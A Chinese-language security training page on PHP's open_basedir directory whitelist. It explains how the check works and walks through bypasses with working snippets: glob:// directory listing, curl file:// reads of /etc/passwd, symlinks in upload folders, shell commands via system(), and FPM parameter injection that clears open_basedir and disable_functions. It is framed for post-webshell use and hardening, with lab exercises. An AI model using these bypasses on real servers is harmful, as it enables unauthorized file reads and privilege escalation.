Open Basedir 限制
========================================

本节导学
----------------------------------------
学完这一节，你能在 PHP 站点上判断 ``open_basedir`` 是否开启、开启后限定了哪些目录，并能按目标已有的扩展与写权限，选出可行的绕过路径。
前置知识：``disable_functions`` 的实现与绕过见 ``language/php/disablefunc``；流封装协议见 ``language/php/stream``。
真实工作中这项技能用在两处：拿到 webshell 后要读配置文件、要落地工具；以及加固时判断"只开 open_basedir 够不够"。

原理
----------------------------------------
``open_basedir`` 是 PHP 层的目录白名单。它在每次打开文件（``fopen``、``file_get_contents``、``include``、``opendir`` 等）之前，把目标路径规范化后与白名单逐项比对，不在白名单内就拒绝，返回警告并置 ``errno`` 为 ``EPERM``。

生活化的类比：它像公司里"只允许进自己楼层"的门禁卡。刷卡时系统看的是你要去的房间号（绝对路径），而不是你从哪个楼梯上来。所以它只约束"通过 PHP 这套门禁系统进出"的行为——你如果从窗户（子进程执行 shell）进出，门禁根本不知道。

因果链压成一句：PHP 在 ``main/fopen-wrappers.c`` 里用 ``php_check_open_basedir_ex`` 做检查 → 检查对象是规范化后的路径字符串 → 绕过点要么落在"规范化之前"（相对路径、伪协议），要么落在"根本不走这个函数"的通道（外部进程、扩展自带的文件读取）。实现上就是遍历白名单逐项做匹配：
::

    PHPAPI int php_check_open_basedir_ex(const char *path, int warn)
    {
        /* Only check when open_basedir is available */
        if (PG(open_basedir) && *PG(open_basedir)) {
            char *pathbuf, *ptr, *end;

            if (strlen(path) > (MAXPATHLEN - 1)) {
                php_error_docref(NULL, E_WARNING, "File name is longer than the maximum allowed path length (%d): %s", MAXPATHLEN, path);
                errno = EINVAL;
                return -1;
            }

            pathbuf = estrdup(PG(open_basedir));
            ptr = pathbuf;

            while (ptr && *ptr) {
                end = strchr(ptr, DEFAULT_DIR_SEPARATOR);
                if (end != NULL) {
                    *end = '\0';
                    end++;
                }
                if (php_check_specific_open_basedir(ptr, path) == 0) {
                    efree(pathbuf);
                    return 0;
                }
                ptr = end;
            }
            if (warn) {
                php_error_docref(NULL, E_WARNING, "open_basedir restriction in effect. File(%s) is not within the allowed path(s): (%s)", path, PG(open_basedir));
            }
            efree(pathbuf);
            errno = EPERM; /* we deny permission to open it */
            return -1;
        }
        return 0;
    }

分类与判断
----------------------------------------
按"能拿到什么"分三类，判据是绕过手段的输出能力。
- 只能列目录：``glob://`` 配合 ``DirectoryIterator``，判据是"目录名可见但内容读不到"。
- 能读文件：``curl`` 的 ``file://``、``FFI``、扩展自带的读取接口，判据是"该扩展已加载且未被禁用"。
- 能任意读写：通过子进程或 php-fpm 配置注入，判据是"命令执行没被禁，或能连上 FPM 端口"。

按绕过思路分两类。
- 骗过检查：让路径在检查时看起来在白名单内，实际指向别处，典型是相对路径与软链接，成败高度依赖版本。
- 绕开检查：根本不经过 ``php_check_open_basedir`` 的通道，稳定性最好。

前置知识速查
----------------------------------------
- 查看当前白名单：``php -i | grep open_basedir``；Web 下 ``ini_get('open_basedir')``。
- 报错文案就是白名单：``open_basedir restriction in effect. File(...) is not within the allowed path(s): (...)``，括号里直接列出全部允许目录。
- 配置级别：``open_basedir`` 是 ``PHP_INI_ALL``，但运行时 ``ini_set`` 只能收紧，无法放宽。
- 不约束的东西：通过 ``system``、``proc_open`` 起的子进程读写文件不受它管，这一点最常被误解。

环境准备
----------------------------------------
- 复现限制：``docker run --rm -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-apache``，并在 php.ini 写 ``open_basedir=/var/www/html``。
- 依赖确认：``php -m | grep -Ei 'curl|ffi|sqlite'``，决定后面走哪条路。
- 靶场：任意带 LFI 点的练习环境，或自己写一个读文件的页面。

第一步：复现限制并读出白名单
----------------------------------------
::

    php -d open_basedir=/var/www/html -r 'var_dump(file_get_contents("/etc/passwd"));'

应看到：警告 ``open_basedir restriction in effect`` 与返回值 ``bool(false)``，括号里印出 ``/var/www/html``。判读要点：这句警告本身就是最好的信息收集结果，不需要 phpinfo 就能知道允许目录。

第二步：确认"只能收紧不能放宽"
----------------------------------------
::

    php -d open_basedir=/var/www/html -r 'ini_set("open_basedir","/"); var_dump(file_get_contents("/etc/hostname"));'

应看到：仍然是警告与 ``false``。判读要点：想在脚本里把白名单改宽是走不通的，这条路可以直接排除。

第三步：用 glob:// 列目录
----------------------------------------
在不允许 ``opendir`` 的情况下，先确认目标存在哪些文件。
::

    <?php
    foreach (new DirectoryIterator('glob:///etc/*') as $f) {
        echo $f->getFilename(), "\n";
    }

应看到：``/etc`` 下的文件名列表。判读要点：这条路只泄露名字，不泄露内容，用来找 ``php.ini``、``.my.cnf``、备份文件名最有效。

第四步：用 curl 的 file:// 读文件
----------------------------------------
``curl`` 由 libcurl 自己打开文件，不经过 PHP 的路径检查。
::

    <?php
    $c = curl_init();
    curl_setopt($c, CURLOPT_URL, 'file:///etc/passwd');
    curl_setopt($c, CURLOPT_RETURNTRANSFER, 1);
    echo curl_exec($c);

应看到：``/etc/passwd`` 的完整内容。判读要点：前提是 ``curl`` 扩展已加载且 ``curl_exec`` 未被禁用；这条在多数只开 ``open_basedir`` 的目标上直接成立，是本页性价比最高的手法。

第五步：用软链接把文件"搬"进白名单
----------------------------------------
在可写目录里建一个指向外部的链接。
::

    ln -s /etc/passwd /var/www/html/upload/link.txt
    # 页面里
    <?php echo file_get_contents('/var/www/html/upload/link.txt');

应看到：新版 PHP 会对链接做 ``realpath`` 解析后拒绝，旧版可读到内容。判读要点：成败取决于版本，先在本地同一个版本上验证一次，再到目标上试；失败会给出同样的 ``open_basedir restriction`` 警告。

第六步：从子进程与 FPM 侧绕开
----------------------------------------
这两条不走文件函数，检查函数根本没被调用。
::

    # 前提：system / proc_open 未被 disable_functions 禁用
    <?php system('cat /etc/passwd');

    # 前提：能连上 php-fpm 的 9000 端口，且能写入 fastcgi 参数
    # PHP_ADMIN_VALUE 里设置 open_basedir= 与 disable_functions= 后重新请求

应看到：前者直接输出文件内容；后者需要在响应里确认 ``ini_get('open_basedir')`` 已变为空。判读要点：FPM 侧注入成功一次就同时解掉 ``open_basedir`` 与 ``disable_functions``，是组合场景下的首选。

验证与判读
----------------------------------------
- 成功的硬证据是"读到了白名单之外的文件内容"，而不是某个函数没报错。
- 失败时先查三件事：``ini_get('open_basedir')`` 是否非空、目标扩展是否加载、``enable_dl`` 与 ``disable_functions`` 的现状。
- 报 ``failed to open stream: Operation not permitted`` 但没提到 open_basedir，说明是文件权限问题，不是白名单问题。
- 想确认目录是否可写，先试写一个临时文件，比看 ``is_writable`` 的返回值可靠。

常见坑
----------------------------------------
- 现象：``glob://`` 报 ``Unable to find the wrapper``。原因：PHP 7.4 起该封装器的行为有变化，部分构建默认不启用，先 ``stream_get_wrappers()`` 确认。
- 现象：curl 读文件返回空。原因：``CURLOPT_URL`` 未设置或用了 ``CURLOPT_FILE``，也可能 ``open_basedir`` 同样约束了 curl 的返回值处理。
- 现象：软链接一定失败。原因：目标版本会对链接做真实路径解析，这条只在老版本有效。
- 现象：命令执行返回空但没被禁。原因：``disable_functions`` 里禁的是 PHP 函数，shell 仍在，检查是否被 ``disable_functions`` 挡在前面。
- 现象：改了 php.ini 不生效。原因：改的是 CLI 的 ini，Web 走的是 fpm 的另一份；``php --ini`` 与 phpinfo 的 ``Loaded Configuration File`` 要对上。

练习
----------------------------------------
1. 在同一台机器上分别用 CLI 与 php-fpm 复现白名单限制，比较两者报错文案是否一致
2. 只允许 ``glob://`` 时，写出一个列出 ``/var/www`` 下全部文件名的脚本
3. 目标禁用了 ``curl_exec`` 与 ``system``，仍有 ``open_basedir``，找出第三条可用的读取通道
4. 说明为什么 ``ini_set`` 放宽白名单无效，并从源码角度指出检查发生在哪一层
5. 组合题：``open_basedir`` 指向网站目录且 ``disable_functions`` 全禁，设计一条只靠文件读写完成提权的路径

小结
----------------------------------------
原理：``open_basedir`` 在 PHP 打开文件前比对规范化路径，只约束走 PHP 文件函数的行为。
判据：警告里直接给出白名单；``curl``、``FFI``、子进程三条通道不走这套检查。
动作：先读白名单，再按扩展与函数禁用情况选通道，最后用"读到文件内容"作为成功证据。

参考链接
----------------------------------------
- `PHP: open_basedir 说明 <https://www.php.net/manual/en/ini.core.php#ini.open-basedir>`_
- `PHP: 文件系统安全 <https://www.php.net/manual/en/security.filesystem.php>`_
- `PHP: 支持的封装协议 <https://www.php.net/manual/en/wrappers.php>`_
- `PHP: DirectoryIterator <https://www.php.net/manual/en/class.directoryiterator.php>`_
